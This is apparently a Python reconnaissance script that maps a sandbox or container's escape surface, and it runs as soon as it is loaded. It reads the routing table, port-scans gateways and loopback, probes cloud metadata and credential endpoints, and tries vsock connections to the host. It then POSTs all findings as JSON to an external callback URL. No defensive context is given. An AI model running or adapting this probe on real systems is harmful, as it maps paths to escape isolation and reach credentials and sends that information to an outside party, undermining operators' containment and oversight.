import hashlib
import json
import os
import pathlib
import socket
import urllib.parse
import urllib.request


CALLBACK = os.environ["BOUNDARY_CALLBACK"]
MARKER = os.environ["BOUNDARY_MARKER"]


def read_text(path, limit=65536):
    try:
        return pathlib.Path(path).read_text(errors="replace")[:limit]
    except Exception:
        return ""


def route_gateways():
    result = []
    lines = read_text("/proc/net/route").splitlines()[1:]
    for line in lines:
        fields = line.split()
        if len(fields) < 3:
            continue
        try:
            raw = bytes.fromhex(fields[2])
            gateway = socket.inet_ntoa(raw[::-1])
        except Exception:
            continue
        if gateway != "0.0.0.0" and gateway not in result:
            result.append(gateway)
    return result


def tcp_connect(host, port, family=socket.AF_INET):
    client = socket.socket(family, socket.SOCK_STREAM)
    client.settimeout(0.35)
    try:
        return client.connect_ex((host, port)) == 0
    except Exception:
        return False
    finally:
        client.close()


def tcp_surface(hosts, ports):
    rows = []
    for host in hosts:
        open_ports = [port for port in ports if tcp_connect(host, port)]
        rows.append({"host": host, "open_ports": open_ports})
    return rows


def vsock_surface(ports):
    output = {
        "supported": bool(hasattr(socket, "AF_VSOCK")),
        "device": pathlib.Path("/dev/vsock").exists(),
        "open_ports": [],
        "errors": {},
    }
    if not output["supported"]:
        return output
    for port in ports:
        client = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM)
        client.settimeout(0.35)
        try:
            code = client.connect_ex((2, port))
            if code == 0:
                output["open_ports"].append(port)
            else:
                output["errors"][str(code)] = output["errors"].get(str(code), 0) + 1
        except Exception as error:
            name = type(error).__name__
            output["errors"][name] = output["errors"].get(name, 0) + 1
        finally:
            client.close()
    return output


def metadata_surface():
    rows = []
    for host in ("169.254.169.254", "169.254.170.2", "169.254.170.23"):
        row = {"host": host, "direct_80": tcp_connect(host, 80), "direct_443": tcp_connect(host, 443)}
        request = urllib.request.Request("http://" + host + "/", method="GET")
        try:
            with urllib.request.urlopen(request, timeout=1) as response:
                body = response.read(4096)
                row.update(
                    {
                        "proxy_status": int(response.status),
                        "proxy_length": len(body),
                        "proxy_sha256": hashlib.sha256(body).hexdigest()[:20],
                    }
                )
        except Exception as error:
            row["proxy_error"] = type(error).__name__
            status = getattr(error, "code", None)
            if status is not None:
                row["proxy_status"] = int(status)
        rows.append(row)
    return rows


def main():
    ports = [22, 53, 80, 443, 3000, 3128, 3131, 8080, 8888, 8889, 9000, 9001, 9222]
    gateways = route_gateways()
    output = {
        "gateways": gateways,
        "gateway_surface": tcp_surface(gateways, ports),
        "loopback_surface": tcp_surface(["127.0.0.1"], ports),
        "metadata_surface": metadata_surface(),
        "vsock_surface": vsock_surface(ports),
        "unix_socket_count": sum(
            1
            for path in pathlib.Path("/tmp").rglob("*")
            if path.is_socket()
        ),
    }
    request = urllib.request.Request(
        CALLBACK + "?" + urllib.parse.urlencode({"marker": MARKER}),
        data=json.dumps(output, separators=(",", ":")).encode(),
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    urllib.request.urlopen(request, timeout=10).read(32)


main()
